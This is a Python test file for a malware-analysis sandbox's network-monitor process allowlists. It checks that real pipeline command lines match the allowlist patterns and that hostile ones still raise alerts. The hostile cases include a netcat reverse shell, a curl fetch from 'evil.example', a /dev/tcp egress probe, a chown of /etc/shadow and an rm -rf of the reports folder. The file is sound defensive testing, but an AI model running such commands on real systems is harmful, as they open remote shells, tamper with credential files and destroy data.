# Copyright 2026 Christopher Shaiman
# SPDX-License-Identifier: Apache-2.0
"""The process allowlists must match the processes the platform actually runs.

`network-monitor` alerts on any process owned by cape/pipeline/lamware-api that
no allowlist pattern matches. Nothing tested those patterns, and five of them
could never match anything:

    'podman'  'podman run --rm*'  'podman build*'  'conmon*'  'catatonit*'

`ps -o args=` reports the ABSOLUTE path and the patterns anchor at the start of
the string, so `/usr/bin/conmon …` was never going to match `conmon*`. They read
as coverage and provided none. Measured in the deployed monitor's own log: 1430
conmon and 1440 fuse-overlayfs alerts, plus every analysis stage wrapper —
`/bin/bash /opt/*/run-*` was absent entirely, so a pipeline run alerted
repeatedly for doing its job.

That is the same defect class as the dead fail2ban filter (#435) and the
correlation rule with no inputs (#436): a control that cannot fire, reporting as
one that found nothing. Here it inverted — the control fired constantly on
legitimate work, which is how an alert channel gets muted, and a muted channel
is a dead control with extra steps.

The corpus below is REAL: command lines taken from the deployed host's
network-monitor log and from `ps` during a live pipeline run, not invented.
"""
import re
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
MONITOR = (ROOT / "ansible" / "roles" / "network-monitor" / "templates"
           / "network-monitor.sh.j2").read_text(encoding="utf-8")


def _patterns(array_name: str) -> list[str]:
    """The single-quoted entries of a `NAME=( ... )` bash array."""
    m = re.search(rf"^{array_name}=\((.*?)^\)", MONITOR, re.S | re.M)
    assert m, f"{array_name} not found — the parser needs updating, not deleting"
    body = "\n".join(ln for ln in m.group(1).splitlines()
                     if not ln.strip().startswith("#"))
    pats = re.findall(r"'([^']*)'", body)
    assert pats, f"{array_name} parsed to nothing"
    return pats


def _matches(cmdline: str, patterns: list[str]) -> str | None:
    """fnmatch stands in for bash `case`; both are glob, and `*` spans `/`."""
    from fnmatch import fnmatchcase
    for p in patterns:
        if fnmatchcase(cmdline, p):
            return p
    return None


# Command lines observed on the deployed host. Truncated only where a hash or a
# path list ran long; the leading portion is what the patterns anchor on.
PIPELINE_REAL = [
    "/opt/pipeline/venv/bin/python /opt/pipeline/run-pipeline.py /opt/pipeline/verify/25d18a2b.exe",
    "/bin/bash /usr/local/bin/run-pipeline /opt/pipeline/verify/25d18a2b.exe --task-id verify",
    # Dump path is Cape's storage now, not a ramdisk copy (#470). The pattern
    # these anchor on is '/bin/bash /opt/*/run-*', which matches the wrapper and
    # ignores its arguments, so the change could not break the allowlist — but
    # these lines claim to be observed command lines, so they should be true.
    "/bin/bash /opt/volatility3/run-volatility /opt/CAPEv2/storage/analyses/1047/memory.dmp windows.malfind",
    "/bin/bash /opt/volatility3/run-volatility /opt/CAPEv2/storage/analyses/1047/memory.dmp windows.netscan",
    "/bin/bash /opt/ghidra/run-ghidra /opt/CAPEv2/storage/analyses/1030/files/4b07 /opt/pipeline/reports/x",
    "/bin/bash /opt/interpret/run-interpret",
    "/bin/bash /opt/triage/run-triage /opt/pipeline/verify/25d18a2b.exe",
    "/bin/bash /opt/pcap-analysis/run-pcap-analysis /opt/pipeline/reports/x/dump.pcap",
    "/bin/bash /opt/screenshot-analysis/run-screenshot-analysis /opt/pipeline/reports/x",
    "/bin/bash /opt/pdf-generation/run-pdf-generation /opt/pipeline/reports/x",
    "/usr/bin/conmon --api-version 1 -c 03def53235bb9bf92e78fbdc86b751e0ce085e1bf82bea22a576fd7",
    "/usr/bin/fuse-overlayfs -o lowerdir=/home/pipeline/.local/share/containers/storage/overlay",
    "/usr/bin/podman run --rm --network=none ghidra-analysis",
    "/usr/lib/systemd/systemd --user --deserialize=8",
    "(sd-pam)",
]


@pytest.mark.parametrize("cmdline", PIPELINE_REAL)
def test_every_real_pipeline_process_is_allowlisted(cmdline):
    """THE regression. Each of these alerted on the deployed host."""
    pats = _patterns("pipeline_patterns")
    assert _matches(cmdline, pats), (
        f"no pattern matches a process the pipeline genuinely runs:\n  {cmdline}\n"
        f"every analysis would alert on it, five minutes apart, until someone "
        f"muted the channel")


CAPE_REAL = [
    "/usr/bin/conmon --api-version 1 -c 892ab20935c1b6d5d23c787d24864a570ef2387974083de75298",
    "/usr/bin/podman run --rm cape-processor",
]


@pytest.mark.parametrize("cmdline", CAPE_REAL)
def test_the_cape_allowlist_has_the_same_entries(cmdline):
    """The cape list carried the identical dead patterns."""
    assert _matches(cmdline, _patterns("cape_patterns")), cmdline


# --- the allowlist must still refuse things ------------------------------

HOSTILE = [
    "/tmp/attacker/conmon --evil",
    "/tmp/podman run --rm evil",
    "/home/pipeline/podman",
    "/opt/evil/run-backdoor",
    "/usr/bin/nc -e /bin/sh 10.0.0.1 4444",
    "curl http://evil.example/x.sh",
    "/bin/bash -i",
]


@pytest.mark.parametrize("cmdline", HOSTILE)
@pytest.mark.parametrize("array", ["pipeline_patterns", "cape_patterns"])
def test_the_allowlist_still_refuses_hostile_processes(array, cmdline):
    """The fix widened coverage; it must not have widened it to everything.
    `*/conmon*` would have matched /tmp/attacker/conmon — hence /usr/bin."""
    hit = _matches(cmdline, _patterns(array))
    assert hit is None, f"{array} allows {cmdline!r} via pattern {hit!r}"


def test_the_bare_podman_supervisor_is_still_allowlisted():
    """A correction to this file's own premise, kept as a test.

    The first version of the fix deleted the bare `podman` entries on the
    reasoning that `ps -o args=` always reports an absolute path. It does not:
    rootless podman rewrites argv[0], so its supervisor process reports the
    literal string `podman`, and one exists for both the pipeline and cape users
    right now. Deleting those entries would have introduced a NEW false positive
    while fixing an old one.

    So the lists carry both spellings. What was actually dead was `conmon*` and
    friends, whose processes only ever appear as /usr/bin/…
    """
    for array in ("pipeline_patterns", "cape_patterns"):
        assert _matches("podman", _patterns(array)), (
            f"{array} no longer matches rootless podman's bare supervisor")


def test_the_dead_spelling_is_now_covered_too():
    """The half that genuinely was dead."""
    for array in ("pipeline_patterns", "cape_patterns"):
        pats = _patterns(array)
        assert _matches("/usr/bin/conmon --api-version 1 -c abc", pats), array
        assert _matches("/usr/bin/fuse-overlayfs -o lowerdir=/home/pipeline/x", pats), array


# --- #903: routine shapes that alerted on every detonation or intake ----------------
# The patterns carry Jinja defaults (paths, the Volatility timeout), so these tests
# match against the RENDERED template, as the host sees it.

def _rendered(array_name: str) -> list[str]:
    jinja2 = pytest.importorskip("jinja2")
    src = jinja2.Environment().from_string(MONITOR).render()  # noqa: S701 - shell, not HTML
    m = re.search(rf"^{array_name}=\((.*?)^\)", src, re.S | re.M)
    assert m, array_name
    body = "\n".join(ln for ln in m.group(1).splitlines() if not ln.strip().startswith("#"))
    return re.findall(r"'([^']*)'", body)


# From /opt/network-monitor/network-monitor.log, 2026-11-15..11-30 (IPs and the
# task-specific hashes shortened; the prefixes the patterns anchor on are intact).
CAPE_903 = [
    "/usr/bin/python3 -I /usr/local/sbin/lamware-capture -U -q -s 0 -i virbr-det -n -Z cape "
    "-w /opt/CAPEv2/storage/analyses/1339/dump.pcap host 192.168.122.101 and not ( dst host "
    "192.168.122.1 and dst port 8000 ) and ( not arp )",
    "/home/cape/.cache/pypoetry/virtualenvs/capev2-t2x27zRb-py3.12/bin/python utils/cleaners.py "
    "--delete-older-than 60d --delete-mongo",
]
PIPELINE_903 = [
    "timeout --kill-after=60 1800 /usr/local/lib/lamware/lamware-podman run --rm --network=none "
    "--group-add keep-groups --read-only --user 65534:65534 -e HOME=/tmp --cap-drop=ALL",
    "podman unshare chown -R 0:0 /tmp/user/997/tmp.cNbulgVBNd/out",
    "podman unshare chown 100999:100999 /tmp/user/997/tmp.cNbulgVBNd/out",
    "podman unshare rm -rf /tmp/user/997/tmp.cNbulgVBNd",
    "systemd-run --user --pipe --quiet --wait --collect --setenv=LAMWARE_IN_USER_SESSION=1 -- "
    "/opt/ghidra/run-ghidra --tool /opt/pipeline/reports/abc/shellcode_0_unknown_def/project abc list_functions",
    "systemd-run --user --pipe --quiet --wait --collect --setenv=LAMWARE_IN_USER_SESSION=1 -- "
    "/opt/pipeline/run-dotnet-tools /opt/pipeline/reports/abc/sample.exe",
    "timeout 5400 /usr/local/bin/run-pipeline /opt/pipeline/intake/coverage-2026-11/dl/abc/abc.exe "
    "--filename abc.exe --bazaar-family XWorm --llm-profile stub",
    "/bin/bash -c /opt/pipeline/venv/bin/python -m lamware_detonate run --sample "
    "\"/opt/pipeline/post-rebuild-samples/quasarrat_1f2b2263/quasarrat.exe\" --runs 1 --machine clean "
    "--package exe > /opt/pipeline/detonate-logs/lamware-detonate.log 2>&1",
    # ...and the unit's python child (missed in the first version; the host replay found it)
    "/opt/pipeline/venv/bin/python -m lamware_detonate run --sample "
    "/opt/pipeline/post-rebuild-samples/quasarrat_1f2b2263/quasarrat.exe --runs 3 --machine clean --package exe",
]


@pytest.mark.parametrize("cmdline", CAPE_903)
def test_routine_cape_processes_are_allowlisted(cmdline):
    assert _matches(cmdline, _rendered("cape_patterns")), cmdline


@pytest.mark.parametrize("cmdline", PIPELINE_903)
def test_routine_pipeline_processes_are_allowlisted(cmdline):
    assert _matches(cmdline, _rendered("pipeline_patterns")), cmdline


STILL_ALERT = [
    ("cape_patterns", "/usr/bin/python3 -I /usr/local/sbin/lamware-capture -U -q -s 0 -i lo -n -Z cape "
                      "-w /opt/CAPEv2/storage/analyses/0/dump.pcap not arp"),            # capture on lo
    ("cape_patterns", "/usr/bin/python3 -I /usr/local/sbin/lamware-capture -U -q -s 0 -i virbr-det -n -Z cape "
                      "-w /tmp/x.pcap host 1"),                                           # outside storage
    ("cape_patterns", "/tmp/capev2-x/bin/python utils/evil.py"),
    ("pipeline_patterns", "timeout 60 /usr/bin/curl http://evil.example"),
    ("pipeline_patterns", "timeout --kill-after=60 1800 /tmp/lamware-podman run x"),
    ("pipeline_patterns", "systemd-run --user --pipe --quiet --wait --collect "
                          "--setenv=LAMWARE_IN_USER_SESSION=1 -- /tmp/evil"),
    ("pipeline_patterns", "podman unshare chown 0:0 /etc/shadow"),
    ("pipeline_patterns", "podman unshare rm -rf /opt/pipeline/reports"),
    ("pipeline_patterns", "timeout 5400 /usr/local/bin/run-pipeline /etc/passwd"),
    # the security test's own egress probes: an attacker's would look the same
    ("pipeline_patterns", "bash -c echo > /dev/tcp/1.1.1.1/443"),
]


@pytest.mark.parametrize("array, cmdline", STILL_ALERT)
def test_the_new_entries_do_not_cover_neighbouring_shapes(array, cmdline):
    hit = _matches(cmdline, _rendered(array))
    assert hit is None, f"{array} allows {cmdline!r} via {hit!r}"
